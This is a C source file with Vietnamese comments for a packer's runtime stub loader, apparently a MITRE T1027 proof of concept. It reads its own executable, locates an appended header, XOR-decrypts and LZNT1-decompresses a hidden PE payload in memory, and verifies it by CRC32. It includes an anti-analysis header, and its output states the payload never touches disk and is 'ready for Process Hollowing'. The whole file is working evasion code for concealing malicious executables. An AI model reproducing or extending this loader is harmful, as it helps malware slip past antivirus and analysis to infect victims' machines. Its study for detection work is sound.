/*
 * stub.c - Runtime Stub Loader
 * S09 PoC - T1027
 *
 * Flow:
 *   1. Tu doc chinh file minh (self-read)
 *   2. Tim PACK_HEADER
 *   3. XOR decrypt -> RtlDecompressBuffer
 *   4. Verify CRC32
 *   5. Hien MessageBox chung minh unpack thanh cong
 *      (an toan tren may that - khong inject)
 *
 * Build:
 *   cl src\stub.c /Fe:bin\stub.exe /nologo /Od /GS- /link
 *     /SUBSYSTEM:WINDOWS /ENTRY:WinMain
 *     /NODEFAULTLIB kernel32.lib ntdll.lib user32.lib
 */

#pragma comment(lib, "kernel32.lib")
#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "iphlpapi.lib")

#include <windows.h>
#include <intrin.h>
#include <stdint.h>

/* Al-khaser inspired anti-analysis */
#include "anti_analysis.h"

/* ── Tu implement CRT (vi /ENTRY:WinMain bypass CRT) ── */
#pragma function(memset)
void *memset(void *dst, int c, size_t n) {
    volatile uint8_t *d = (volatile uint8_t*)dst;
    for (size_t i = 0; i < n; i++) d[i] = (uint8_t)c;
    return dst;
}
static void *my_memcpy(void *dst, const void *src, size_t n) {
    uint8_t *d = (uint8_t*)dst;
    const uint8_t *s = (const uint8_t*)src;
    for (size_t i = 0; i < n; i++) d[i] = s[i];
    return dst;
}

/* ── RtlDecompressBuffer ── */
typedef NTSTATUS (NTAPI *pfnRtlDecompress)(
    USHORT, PUCHAR, ULONG, PUCHAR, ULONG, PULONG);

/* ── PACK_HEADER (phai khop voi packer.c) ── */
#define PACK_MAGIC 0x4B50594D
#define KEY_SIZE   16

#pragma pack(push, 1)
typedef struct {
    uint32_t magic;
    uint8_t  version;
    uint8_t  key[KEY_SIZE];
    uint32_t orig_size;
    uint32_t comp_size;
    uint32_t enc_size;
    uint32_t crc32_orig;
    uint8_t  reserved[8];
} PACK_HEADER;
#pragma pack(pop)

/* ── CRC32 ── */
static uint32_t g_crc[256];
static void crc32_init(void) {
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int j = 0; j < 8; j++)
            c = (c&1) ? (0xEDB88320u^(c>>1)) : (c>>1);
        g_crc[i] = c;
    }
}
static uint32_t crc32_calc(const uint8_t *d, size_t n) {
    uint32_t c = 0xFFFFFFFFu;
    for (size_t i = 0; i < n; i++)
        c = g_crc[(c^d[i])&0xFF]^(c>>8);
    return c ^ 0xFFFFFFFFu;
}

/* ── XOR decrypt (phai khop voi packer.c) ── */
static void xor_crypt(uint8_t *data, size_t len,
                      const uint8_t *key, size_t klen) {
    for (size_t i = 0; i < len; i++) {
        uint8_t k     = key[i % klen];
        uint8_t shift = (uint8_t)(i % 7);
        k = (uint8_t)((k << shift) | (k >> (8 - shift)));
        data[i] ^= k;
    }
}

/* ── Self-read: doc chinh file minh, tim PACK_HEADER ── */
static uint8_t *self_read_payload(PACK_HEADER *out_hdr,
                                  size_t *out_enc_size) {
    char self_path[MAX_PATH];
    GetModuleFileNameA(NULL, self_path, MAX_PATH);

    HANDLE hf = CreateFileA(self_path, GENERIC_READ,
                            FILE_SHARE_READ, NULL,
                            OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) return NULL;

    DWORD fsz = GetFileSize(hf, NULL);
    uint8_t *buf = (uint8_t*)VirtualAlloc(NULL, fsz,
                   MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!buf) { CloseHandle(hf); return NULL; }

    DWORD rd = 0;
    ReadFile(hf, buf, fsz, &rd, NULL);
    CloseHandle(hf);

    /* Scan tu cuoi file de tim PACK_HEADER */
    for (int off = (int)(fsz - sizeof(PACK_HEADER));
             off >= 0; off--) {
        PACK_HEADER *h = (PACK_HEADER*)(buf + off);
        if (h->magic     == PACK_MAGIC &&
            h->version   >= 1          &&
            h->orig_size >  0          &&
            h->comp_size >  0          &&
            h->comp_size <  h->orig_size * 2) {

            *out_hdr      = *h;
            *out_enc_size = h->enc_size;

            uint8_t *payload = (uint8_t*)VirtualAlloc(
                NULL, h->enc_size,
                MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (payload)
                my_memcpy(payload,
                          buf + off + sizeof(PACK_HEADER),
                          h->enc_size);
            VirtualFree(buf, 0, MEM_RELEASE);
            return payload;
        }
    }
    VirtualFree(buf, 0, MEM_RELEASE);
    return NULL;
}

/* ═══════════════════════════════════════════
   WINMAIN - Entry point cua stub
   ═══════════════════════════════════════════ */
int WINAPI WinMain(HINSTANCE h, HINSTANCE p,
                   LPSTR cmd, int show) {
    (void)h; (void)p; (void)cmd; (void)show;

    crc32_init();

    /* 1. Doc payload tu chinh file minh */
    PACK_HEADER hdr;
    size_t enc_size = 0;
    uint8_t *enc = self_read_payload(&hdr, &enc_size);
    if (!enc) {
        MessageBoxA(NULL,
            "ERROR: PACK_HEADER not found!",
            "Stub Loader", MB_OK|MB_ICONERROR);
        return 1;
    }

    /* 2. XOR decrypt */
    xor_crypt(enc, enc_size, hdr.key, KEY_SIZE);

    /* 3. Alloc buffer cho PE goc */
    uint8_t *pe_buf = (uint8_t*)VirtualAlloc(
        NULL, hdr.orig_size,
        MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!pe_buf) {
        VirtualFree(enc, 0, MEM_RELEASE);
        return 1;
    }

    /* 4. LZNT1 Decompress */
    pfnRtlDecompress fnDecomp = (pfnRtlDecompress)
        GetProcAddress(GetModuleHandleA("ntdll.dll"),
                       "RtlDecompressBuffer");
    if (!fnDecomp) {
        VirtualFree(enc,    0, MEM_RELEASE);
        VirtualFree(pe_buf, 0, MEM_RELEASE);
        return 1;
    }

    ULONG final_size = 0;
    NTSTATUS st = fnDecomp(
        0x0002,                  /* LZNT1 */
        pe_buf, (ULONG)hdr.orig_size,
        enc,    (ULONG)enc_size,
        &final_size);

    VirtualFree(enc, 0, MEM_RELEASE);

    if (st != 0 || final_size != hdr.orig_size) {
        MessageBoxA(NULL,
            "ERROR: Decompress failed!",
            "Stub Loader", MB_OK|MB_ICONERROR);
        VirtualFree(pe_buf, 0, MEM_RELEASE);
        return 1;
    }

    /* 5. Verify CRC32 */
    uint32_t crc = crc32_calc(pe_buf, final_size);
    int crc_ok   = (crc == hdr.crc32_orig);

    /* 6. Kiem tra MZ header */
    int is_pe = (pe_buf[0] == 'M' && pe_buf[1] == 'Z');

    /* 7. Hien thi ket qua - chung minh unpack thanh cong */
    char msg[512];
    wsprintfA(msg,
        "[ S09 PoC - T1027 Binary Packing ]\r\n"
        "================================\r\n\r\n"
        "UNPACK THANH CONG!\r\n\r\n"
        "Payload size : %lu bytes\r\n"
        "CRC32 verify : 0x%08X  [%s]\r\n"
        "MZ header    : %s\r\n"
        "Encrypted sz : %zu bytes\r\n"
        "Key (hex)    : %02X%02X%02X%02X...\r\n\r\n"
        "-> Payload da giai ma hoan toan trong RAM\r\n"
        "-> Khong co file nao ghi ra disk\r\n"
        "-> San sang de Process Hollowing",
        (unsigned long)final_size,
        (unsigned int)crc,
        crc_ok ? "OK" : "FAIL",
        is_pe  ? "MZ - Valid PE" : "INVALID",
        enc_size,
        hdr.key[0], hdr.key[1], hdr.key[2], hdr.key[3]);

    MessageBoxA(NULL, msg,
                "S09 Stub Loader - Unpack Demo",
                MB_OK | MB_ICONINFORMATION);

    /* 8. Xoa sach khoi RAM */
    SecureZeroMemory(pe_buf, final_size);
    VirtualFree(pe_buf, 0, MEM_RELEASE);
    return 0;
}